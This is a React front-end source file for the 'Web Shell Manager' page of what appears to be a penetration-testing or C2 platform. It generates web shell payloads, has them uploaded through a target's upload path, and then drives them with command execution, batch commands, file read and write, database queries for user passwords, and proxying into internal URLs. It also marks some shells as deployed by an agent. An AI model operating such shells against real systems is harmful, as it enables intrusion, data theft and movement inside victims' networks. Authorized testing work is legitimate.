"use client";

import * as React from "react";

import { useMutation, useQuery, useQueryClient } from "@tanstack/react-query";
import {
  Code2Icon,
  DownloadIcon,
  FolderIcon,
  Loader2Icon,
  PlayIcon,
  PlusIcon,
  RefreshCwIcon,
  ShieldCheckIcon,
  TerminalIcon,
  Trash2Icon,
} from "lucide-react";
import { toast } from "sonner";

import { ReadErrorNotice } from "@/components/read-error-notice";
import { Alert, AlertDescription, AlertTitle } from "@/components/ui/alert";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Textarea } from "@/components/ui/textarea";
import { t } from "@/i18n";
import { api } from "@/lib/api";
import { formatShortDateTime } from "@/lib/format";
import type { ShellCommand, WebShell } from "@/lib/types";

// Web Shell Manager: the shells this engagement placed on authorized targets.
// Generate a payload, drop it through the target's upload path, record the URL
// it answers on, then drive it from here — command, file manager, health
// check, DB client, HTTP proxy through the shell, integrity verify and batch
// exec. Everything recorded.

const KINDS = ["php", "jsp", "jspx", "asp", "aspx", "cfm", "py", "js", "pl", "rb", "sh"];
const ACTIONS = ["cmd", "info", "ls", "read", "write", "dbquery", "proxy", "verify"];
const DB_TYPES = ["mysql", "pgsql", "sqlite", "mssql"];

const STATUS_VARIANT: Record<string, "default" | "secondary" | "outline" | "destructive"> = {
  deployed: "default",
  staged: "secondary",
  dead: "destructive",
};

function randomKey(): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
  let s = "";
  for (let i = 0; i < 24; i++) s += alphabet[Math.floor(Math.random() * alphabet.length)];
  return s;
}

export default function WebshellPage() {
  const qc = useQueryClient();
  const listQuery = useQuery({
    queryKey: ["webshells"],
    queryFn: () => api.webshells(),
    refetchInterval: 30000,
  });

  const [kind, setKind] = React.useState("php");
  const [name, setName] = React.useState("");
  const [key, setKey] = React.useState(randomKey);
  const [url, setUrl] = React.useState("");
  const [localization, setLocalization] = React.useState("");
  const [authorized, setAuthorized] = React.useState(false);
  const [batchCmd, setBatchCmd] = React.useState("whoami");
  const [batchOut, setBatchOut] = React.useState<
    { shell_id: number; name: string; http_status: number; output: string; error: string; elapsed_ms: number }[]
  >([]);

  const createMut = useMutation({
    mutationFn: () =>
      api.createWebshell({
        kind,
        name: name || undefined,
        key,
        url: url || undefined,
        localization: localization || undefined,
      }),
    onSuccess: async (shell) => {
      toast.success(t("Web shell registered: {name}", { name: shell.name || shell.filename }));
      setUrl("");
      setLocalization("");
      setName("");
      setKey(randomKey());
      await qc.invalidateQueries({ queryKey: ["webshells"] });
    },
    onError: (e: Error) => toast.error(e.message),
  });

  const batchMut = useMutation({
    mutationFn: () => {
      const ids = (listQuery.data?.shells ?? []).filter((s) => s.url && s.status !== "dead").map((s) => s.id);
      return api.webshellExecBatch(batchCmd, ids);
    },
    onSuccess: (r) => {
      setBatchOut(r.results);
      void qc.invalidateQueries({ queryKey: ["webshells"] });
    },
    onError: (e: Error) => toast.error(e.message),
  });

  const cleanupMut = useMutation({
    mutationFn: () => api.c2Cleanup(),
    onSuccess: async (r) => {
      toast.success(t("Cleanup queued: {i} implants, {s} shells marked dead", { i: r.implants_died, s: r.shells_dead }));
      await qc.invalidateQueries({ queryKey: ["webshells"] });
    },
    onError: (e: Error) => toast.error(e.message),
  });

  const canCreate = authorized && !createMut.isPending;

  return (
    <div className="flex flex-col gap-4 md:gap-6">
      <div className="flex items-start justify-between gap-3">
        <div>
          <h1 className="flex items-center gap-2 font-semibold text-xl">
            <Code2Icon className="size-5" />
            {t("Web Shell Manager")}
          </h1>
          <p className="text-muted-foreground text-sm">
            {t(
              "Generate, deploy and drive web shells on authorized targets: payloads, URLs and every action are recorded with output.",
            )}
          </p>
        </div>
        <Button
          variant="outline"
          size="sm"
          onClick={() => {
            if (confirm(t("Mark every web shell and implant dead (engagement cleanup)?"))) cleanupMut.mutate();
          }}
        >
          <ShieldCheckIcon className="size-4" />
          {t("Engagement cleanup")}
        </Button>
      </div>

      <Card>
        <CardHeader>
          <CardTitle>{t("New web shell")}</CardTitle>
          <CardDescription>
            {t(
              "Pick the kind matching the target's runtime, keep the generated key, upload the payload file through the target's upload path, then set the URL it answers on.",
            )}
          </CardDescription>
        </CardHeader>
        <CardContent className="flex flex-col gap-4">
          <div className="grid gap-4 sm:grid-cols-2">
            <div className="flex flex-col gap-2">
              <Label htmlFor="ws-kind">{t("Kind")}</Label>
              <Select value={kind} onValueChange={setKind}>
                <SelectTrigger id="ws-kind">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  {KINDS.map((k) => (
                    <SelectItem key={k} value={k}>
                      {k}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            </div>
            <div className="flex flex-col gap-2">
              <Label htmlFor="ws-name">{t("Label (optional)")}</Label>
              <Input id="ws-name" value={name} onChange={(e) => setName(e.target.value)} placeholder="shop upload shell" />
            </div>
            <div className="flex flex-col gap-2">
              <Label htmlFor="ws-key">{t("Shell key")}</Label>
              <Input id="ws-key" value={key} onChange={(e) => setKey(e.target.value)} className="font-mono" />
            </div>
            <div className="flex flex-col gap-2">
              <Label htmlFor="ws-url">{t("URL (set once it answers)")}</Label>
              <Input
                id="ws-url"
                value={url}
                onChange={(e) => setUrl(e.target.value)}
                placeholder="https://target.example.com/uploads/shell.php"
              />
            </div>
            <div className="flex flex-col gap-2 sm:col-span-2">
              <Label htmlFor="ws-loc">{t("Localization (optional)")}</Label>
              <Input
                id="ws-loc"
                value={localization}
                onChange={(e) => setLocalization(e.target.value)}
                placeholder="/var/www/html/uploads/shell.php"
              />
            </div>
          </div>
          <label htmlFor="ws-auth" className="flex items-start gap-2 text-sm">
            <input
              id="ws-auth"
              type="checkbox"
              className="mt-0.5"
              checked={authorized}
              onChange={(e) => setAuthorized(e.target.checked)}
            />
            {t("I am authorized to test this target, and the shell will only be used within the engagement scope.")}
          </label>
          <Button className="w-fit" disabled={!canCreate} onClick={() => createMut.mutate()}>
            {createMut.isPending ? <Loader2Icon className="size-4 animate-spin" /> : <PlusIcon className="size-4" />}
            {t("Generate & register")}
          </Button>
        </CardContent>
      </Card>

      <Card>
        <CardHeader>
          <CardTitle>{t("Batch exec")}</CardTitle>
          <CardDescription>{t("Run one command through every live shell that has a URL recorded.")}</CardDescription>
        </CardHeader>
        <CardContent className="flex flex-col gap-3">
          <div className="flex flex-col gap-2 sm:flex-row">
            <Input
              value={batchCmd}
              onChange={(e) => setBatchCmd(e.target.value)}
              className="font-mono"
              placeholder="whoami"
            />
            <Button
              className="shrink-0"
              disabled={!batchCmd.trim() || batchMut.isPending}
              onClick={() => batchMut.mutate()}
            >
              {batchMut.isPending ? <Loader2Icon className="size-4 animate-spin" /> : <PlayIcon className="size-4" />}
              {t("Run on all")}
            </Button>
          </div>
          {batchOut.length > 0 && (
            <div className="flex flex-col gap-2">
              {batchOut.map((r) => (
                <pre key={r.shell_id} className="max-h-40 overflow-auto rounded-md bg-muted p-2 font-mono text-xs whitespace-pre-wrap">
                  {r.name || `#${r.shell_id}`} · HTTP {r.http_status} · {r.elapsed_ms} ms
                  {r.error ? ` · ${r.error}` : ""}
                  {"\n"}
                  {r.output || t("(no output)")}
                </pre>
              ))}
            </div>
          )}
        </CardContent>
      </Card>

      <Card>
        <CardHeader className="flex-row items-center justify-between space-y-0">
          <CardTitle>{t("Deployed shells")}</CardTitle>
          <Button variant="ghost" size="sm" onClick={() => void qc.invalidateQueries({ queryKey: ["webshells"] })}>
            <RefreshCwIcon className="size-4" />
          </Button>
        </CardHeader>
        <CardContent className="flex flex-col gap-4">
          {listQuery.error && <ReadErrorNotice error={listQuery.error} onRetry={() => void listQuery.refetch()} />}
          {listQuery.data && listQuery.data.shells.length === 0 && (
            <p className="text-muted-foreground text-sm">{t("No shells registered yet.")}</p>
          )}
          {listQuery.data?.shells.map((shell) => (
            <ShellRow key={shell.id} shell={shell} />
          ))}
        </CardContent>
      </Card>
    </div>
  );
}

function ShellRow({ shell }: { shell: WebShell }) {
  const qc = useQueryClient();
  const [action, setAction] = React.useState("cmd");
  // Per-action fields
  const [command, setCommand] = React.useState("whoami");
  const [path, setPath] = React.useState("");
  const [content, setContent] = React.useState("");
  const [dbType, setDbType] = React.useState("mysql");
  const [dbHost, setDbHost] = React.useState("");
  const [dbUser, setDbUser] = React.useState("");
  const [dbPass, setDbPass] = React.useState("");
  const [dbName, setDbName] = React.useState("");
  const [query, setQuery] = React.useState("");
  const [proxyURL, setProxyURL] = React.useState("");
  const [proxyMethod, setProxyMethod] = React.useState("GET");
  const [lastCmd, setLastCmd] = React.useState<ShellCommand | null>(null);
  const [urlDraft, setUrlDraft] = React.useState(shell.url);
  const [listing, setListing] = React.useState<string[]>([]);

  const actionMut = useMutation({
    mutationFn: async () => {
      if (action === "cmd") return api.webshellAction(shell.id, { action: "cmd", query: command });
      if (action === "info") return api.webshellAction(shell.id, { action: "info" });
      if (action === "ls") return api.webshellAction(shell.id, { action: "ls", path });
      if (action === "read") return api.webshellAction(shell.id, { action: "read", path });
      if (action === "write") return api.webshellAction(shell.id, { action: "write", path, content });
      if (action === "dbquery")
        return api.webshellAction(shell.id, {
          action: "dbquery",
          dbtype: dbType,
          host: dbHost,
          user: dbUser,
          pass: dbPass,
          dbname: dbName,
          query,
        });
      if (action === "proxy") return api.webshellAction(shell.id, { action: "proxy", url: proxyURL, method: proxyMethod });
      return api.webshellAction(shell.id, { action: "verify" });
    },
    onSuccess: (cmd) => {
      setLastCmd(cmd);
      if (action === "ls") {
        try {
          const arr = JSON.parse(cmd.output);
          if (Array.isArray(arr)) setListing(arr.map(String));
        } catch {
          setListing([]);
        }
      }
      if (action === "info") toast.success(t("Shell answered HTTP {code}", { code: cmd.http_status }));
      if (action === "verify") toast.message(cmd.output);
      void qc.invalidateQueries({ queryKey: ["webshells"] });
    },
    onError: (e: Error) => toast.error(e.message),
  });
  const urlMut = useMutation({
    mutationFn: () => api.updateWebshell(shell.id, { url: urlDraft }),
    onSuccess: async () => {
      toast.success(t("URL saved."));
      await qc.invalidateQueries({ queryKey: ["webshells"] });
    },
    onError: (e: Error) => toast.error(e.message),
  });
  const delMut = useMutation({
    mutationFn: () => api.deleteWebshell(shell.id),
    onSuccess: async () => {
      toast.success(t("Shell removed from the manager."));
      await qc.invalidateQueries({ queryKey: ["webshells"] });
    },
    onError: (e: Error) => toast.error(e.message),
  });

  return (
    <div className="flex flex-col gap-3 rounded-lg border p-4">
      <div className="flex flex-wrap items-start justify-between gap-3">
        <div className="min-w-0">
          <div className="flex items-center gap-2">
            <span className="truncate font-semibold">{shell.name || shell.filename}</span>
            <Badge variant={STATUS_VARIANT[shell.status] ?? "outline"}>{shell.status}</Badge>
            <Badge variant="secondary">{shell.kind}</Badge>
            {shell.owner === "agent" && <Badge variant="outline">{t("agent")}</Badge>}
            {shell.last_verify_ok === true && <Badge variant="default">{t("verified")}</Badge>}
            {shell.last_verify_ok === false && <Badge variant="destructive">{t("changed on target")}</Badge>}
          </div>
          <div className="truncate font-mono text-muted-foreground text-xs">
            key: {shell.shell_key} · {shell.localization || shell.filename}
          </div>
        </div>
        <div className="flex shrink-0 items-center gap-2">
          <Button
            variant="outline"
            size="sm"
            disabled={actionMut.isPending}
            onClick={() => {
              setAction("info");
              api
                .webshellAction(shell.id, { action: "info" })
                .then((cmd) => {
                  setLastCmd(cmd);
                  toast.message(t("Shell answered HTTP {code}", { code: cmd.http_status }));
                  void qc.invalidateQueries({ queryKey: ["webshells"] });
                })
                .catch((e: Error) => toast.error(e.message));
            }}
          >
            <ShieldCheckIcon className="size-4" />
            {t("Check")}
          </Button>
          <Button variant="outline" size="sm" onClick={() => void api.downloadWebshellPayload(shell)}>
            <DownloadIcon className="size-4" />
            {t("Payload")}
          </Button>
          <Button
            variant="ghost"
            size="sm"
            onClick={() => {
              if (confirm(t("Remove this shell from the manager?"))) delMut.mutate();
            }}
          >
            <Trash2Icon className="size-4" />
          </Button>
        </div>
      </div>

      <div className="flex flex-col gap-2 sm:flex-row sm:items-end">
        <div className="flex min-w-0 flex-1 flex-col gap-1">
          <Label htmlFor={`ws-url-${shell.id}`}>{t("Shell URL")}</Label>
          <Input
            id={`ws-url-${shell.id}`}
            value={urlDraft}
            onChange={(e) => setUrlDraft(e.target.value)}
            className="font-mono"
            placeholder="https://target.example.com/uploads/shell.php"
          />
        </div>
        <Button
          variant="outline"
          size="sm"
          className="shrink-0"
          disabled={urlDraft === shell.url || urlMut.isPending}
          onClick={() => urlMut.mutate()}
        >
          {t("Save URL")}
        </Button>
      </div>

      {shell.url === "" ? (
        <Alert>
          <TerminalIcon />
          <AlertTitle>{t("No URL recorded yet")}</AlertTitle>
          <AlertDescription>
            {t("Set the addressable URL above; actions run from here need it. Until then the payload is downloadable.")}
          </AlertDescription>
        </Alert>
      ) : (
        <div className="flex flex-col gap-2">
          <div className="flex flex-wrap items-end gap-2">
            <div className="flex flex-col gap-1">
              <Label htmlFor={`ws-act-${shell.id}`}>{t("Action")}</Label>
              <Select value={action} onValueChange={setAction}>
                <SelectTrigger id={`ws-act-${shell.id}`} className="w-36">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  {ACTIONS.map((a) => (
                    <SelectItem key={a} value={a}>
                      {a}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            </div>
            {action === "cmd" && (
              <div className="flex min-w-0 flex-1 flex-col gap-1">
                <Label htmlFor={`ws-cmd-${shell.id}`}>{t("Command")}</Label>
                <Input
                  id={`ws-cmd-${shell.id}`}
                  value={command}
                  onChange={(e) => setCommand(e.target.value)}
                  className="font-mono"
                />
              </div>
            )}
            {(action === "ls" || action === "read" || action === "write") && (
              <div className="flex min-w-0 flex-1 flex-col gap-1">
                <Label htmlFor={`ws-path-${shell.id}`}>{t("Path")}</Label>
                <Input
                  id={`ws-path-${shell.id}`}
                  value={path}
                  onChange={(e) => setPath(e.target.value)}
                  className="font-mono"
                  placeholder="/var/www/html"
                />
              </div>
            )}
            {action === "proxy" && (
              <>
                <div className="flex flex-col gap-1">
                  <Label>{t("Method")}</Label>
                  <Select value={proxyMethod} onValueChange={setProxyMethod}>
                    <SelectTrigger className="w-24">
                      <SelectValue />
                    </SelectTrigger>
                    <SelectContent>
                      {["GET", "POST", "HEAD"].map((m) => (
                        <SelectItem key={m} value={m}>
                          {m}
                        </SelectItem>
                      ))}
                    </SelectContent>
                  </Select>
                </div>
                <div className="flex min-w-0 flex-1 flex-col gap-1">
                  <Label>{t("Internal URL (fetched by the target)")}</Label>
                  <Input
                    value={proxyURL}
                    onChange={(e) => setProxyURL(e.target.value)}
                    className="font-mono"
                    placeholder="http://127.0.0.1:8080/admin"
                  />
                </div>
              </>
            )}
            {action !== "dbquery" && (
              <Button
                className="shrink-0"
                disabled={actionMut.isPending || (action === "cmd" && !command.trim())}
                onClick={() => actionMut.mutate()}
              >
                {actionMut.isPending ? <Loader2Icon className="size-4 animate-spin" /> : <TerminalIcon className="size-4" />}
                {t("Run")}
              </Button>
            )}
          </div>

          {action === "write" && (
            <div className="flex flex-col gap-1">
              <Label>{t("File content")}</Label>
              <Textarea value={content} onChange={(e) => setContent(e.target.value)} rows={4} className="font-mono text-xs" />
            </div>
          )}

          {action === "dbquery" && (
            <div className="flex flex-col gap-2 rounded-md border p-3">
              <div className="grid gap-2 sm:grid-cols-5">
                <Select value={dbType} onValueChange={setDbType}>
                  <SelectTrigger>
                    <SelectValue />
                  </SelectTrigger>
                  <SelectContent>
                    {DB_TYPES.map((d) => (
                      <SelectItem key={d} value={d}>
                        {d}
                      </SelectItem>
                    ))}
                  </SelectContent>
                </Select>
                <Input placeholder="host" value={dbHost} onChange={(e) => setDbHost(e.target.value)} />
                <Input placeholder="user" value={dbUser} onChange={(e) => setDbUser(e.target.value)} />
                <Input placeholder="password" value={dbPass} onChange={(e) => setDbPass(e.target.value)} />
                <Input placeholder="database / file" value={dbName} onChange={(e) => setDbName(e.target.value)} />
              </div>
              <Textarea
                placeholder="SELECT user,password FROM users LIMIT 5"
                value={query}
                onChange={(e) => setQuery(e.target.value)}
                rows={2}
                className="font-mono text-xs"
              />
              <Button
                className="w-fit"
                disabled={actionMut.isPending || !query.trim()}
                onClick={() => actionMut.mutate()}
              >
                <PlayIcon className="size-4" />
                {t("Run query")}
              </Button>
            </div>
          )}

          {listing.length > 0 && action === "ls" && (
            <div className="flex flex-wrap items-center gap-1">
              {listing.slice(0, 200).map((f) => (
                <button
                  key={f}
                  type="button"
                  className="rounded border px-2 py-1 font-mono text-xs hover:bg-muted"
                  onClick={() => {
                    setPath((path ? path.replace(/\/+$/, "") : "") + "/" + f);
                    setAction("read");
                  }}
                >
                  {f}
                </button>
              ))}
            </div>
          )}

          {lastCmd ? (
            <div className="flex flex-col gap-1">
              <span className="text-muted-foreground text-xs">
                HTTP {lastCmd.http_status} · {lastCmd.elapsed_ms} ms · {formatShortDateTime(lastCmd.created_at)}
              </span>
              <pre className="max-h-72 overflow-auto rounded-md bg-muted p-3 font-mono text-xs whitespace-pre-wrap">
                {lastCmd.error ? `${lastCmd.error}\n` : ""}
                {lastCmd.output || t("(no output)")}
              </pre>
            </div>
          ) : null}

          {action === "ls" && (
            <div className="flex items-center gap-2 text-xs text-muted-foreground">
              <FolderIcon className="size-3" />
              {t("Type a directory path and Run to list it.")}
            </div>
          )}

          <p className="text-muted-foreground text-xs">
            {t("{n} commands recorded", { n: shell.command_count })}
            {shell.last_command_at ? ` · ${t("last")} ${formatShortDateTime(shell.last_command_at)}` : ""}
          </p>
        </div>
      )}
    </div>
  );
}
